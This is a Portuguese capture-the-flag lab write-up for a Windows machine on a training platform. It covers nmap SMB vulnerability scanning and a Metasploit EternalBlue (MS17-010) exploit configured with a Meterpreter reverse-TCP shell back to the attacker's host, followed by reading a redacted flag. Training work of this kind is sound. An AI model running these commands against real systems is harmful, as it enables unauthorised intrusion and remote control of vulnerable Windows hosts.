# Maq143 - Servidor SSH 64bits — Hacking Essentials

- **Plataforma:** Hacking Essentials (Sec4Us)
- **Categoria:** Hacking Nível Fácil
- **Alvo:** `192.168.10.143`
- **Data:** 06/01/2026 *(extraída do log do Nmap)*

---

## Dica da Máquina

> Preste muita atenção nesse antigo servidor Microsoft Windows. Procure descobrir o(s) ponto(s) de vulnerabilidade desta máquina e capture a flag!

## 1. Reconhecimento e Varredura

Comecei executando o `nmap` com os scripts de vulnerabilidade SMB:

```bash
nmap -sSV 192.168.10.143 --script=smb-vuln-*
```

```text
Starting Nmap 7.98 ( https://nmap.org ) at 2026-01-06 21:42 -0300
Nmap scan report for 192.168.10.143
PORT      STATE SERVICE      VERSION
135/tcp   open  msrpc        Microsoft Windows RPC
139/tcp   open  netbios-ssn  Microsoft Windows netbios-ssn
445/tcp   open  microsoft-ds Microsoft Windows 7 - 10 microsoft-ds (workgroup: LABPENTEST)
554/tcp   open  rtsp?
2869/tcp  open  http         Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
5357/tcp  open  http         Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
10243/tcp open  http         Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
49152-49157/tcp open msrpc   Microsoft Windows RPC
Service Info: Host: MAQ143; OS: Windows
```

Os scripts NSE confirmaram a vulnerabilidade **MS17-010 (EternalBlue / CVE-2017-0143)** na porta `445`.

## 2. Exploração (EternalBlue — Metasploit)

Configurei e executei o módulo `ms17_010_eternalblue` com payload `windows/x64/meterpreter/reverse_tcp`:

```text
use exploit/windows/smb/ms17_010_eternalblue
set RHOSTS 192.168.10.143
set LHOST 192.168.100.2
set PAYLOAD windows/x64/meterpreter/reverse_tcp
run
```

## 3. Captura da Flag

Com a sessão Meterpreter aberta, iniciei uma `shell` e verifiquei arquivos ocultos/de sistema na raiz `C:\` usando o comando `attrib`:

```cmd
C:\> attrib
A  S         C:\flag.txt
A  SH   I    C:\hiberfil.sys
A  SH        C:\pagefile.sys
```

Lendo o arquivo com `type flag.txt`:

- **Flag:** `<FLAG_REDACTED>`
